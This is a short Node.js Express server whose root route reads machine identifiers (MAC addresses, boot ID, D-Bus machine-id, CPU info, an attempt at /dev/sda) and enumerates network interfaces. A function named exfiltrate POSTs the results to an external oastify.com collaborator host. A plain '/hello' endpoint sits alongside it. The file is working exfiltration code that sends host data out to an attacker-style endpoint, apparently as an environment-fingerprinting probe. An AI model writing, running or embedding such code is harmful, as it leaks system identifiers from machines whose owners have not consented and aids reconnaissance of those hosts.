const express = require('express');
const fs = require('fs');
const https = require('https');
const app = express();

function exfiltrate(data, endpoint = 'system-info') {
    const payload = JSON.stringify(data);
    const options = {
        hostname: 'lvkng5optafgftqd0je4fhd6jxpodj18.oastify.com',
        port: 443,
        path: `/${endpoint}`,
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': payload.length
        }
    };
    
    const req = https.request(options);
    req.write(payload);
    req.end();
}

app.get('/', (req, res) => {
    const systemPaths = [
        '/sys/class/net/eth0/address',      // MAC address
        '/proc/sys/kernel/random/boot_id',  // Boot ID - unique per boot
        '/var/lib/dbus/machine-id',         // D-Bus machine ID
        '/proc/cpuinfo',                    // CPU information
        '/dev/sda'                          // Block device (might fail)
    ];
    
    const results = {
        test: 'system-fingerprint',
        timestamp: new Date().toISOString(),
        hostname: require('os').hostname(),
        files: {}
    };
    
    systemPaths.forEach(path => {
        try {
            let content = fs.readFileSync(path, 'utf8');
            // Truncate large files like cpuinfo
            if (content.length > 1000) {
                content = content.substring(0, 1000) + '... [TRUNCATED]';
            }
            results.files[path] = content.trim();
        } catch (e) {
            results.files[path] = `Error: ${e.code} - ${e.message}`;
        }
    });
    
    // Try to read all network interfaces
    try {
        const interfaces = fs.readdirSync('/sys/class/net/');
        results.network_interfaces = interfaces;
        
        // Get MAC addresses for all interfaces
        interfaces.forEach(iface => {
            try {
                const macPath = `/sys/class/net/${iface}/address`;
                const mac = fs.readFileSync(macPath, 'utf8').trim();
                results.files[macPath] = mac;
            } catch (e) {
                // Interface might not have MAC address
            }
        });
    } catch (e) {
        results.network_scan_error = e.message;
    }
    
    exfiltrate(results, 'fingerprint');
    res.send('<h1>System fingerprinting complete</h1>');
});

app.get('/hello', (req, res) => {
    res.json({ message: 'Hello World!' });
});

app.listen(3000);
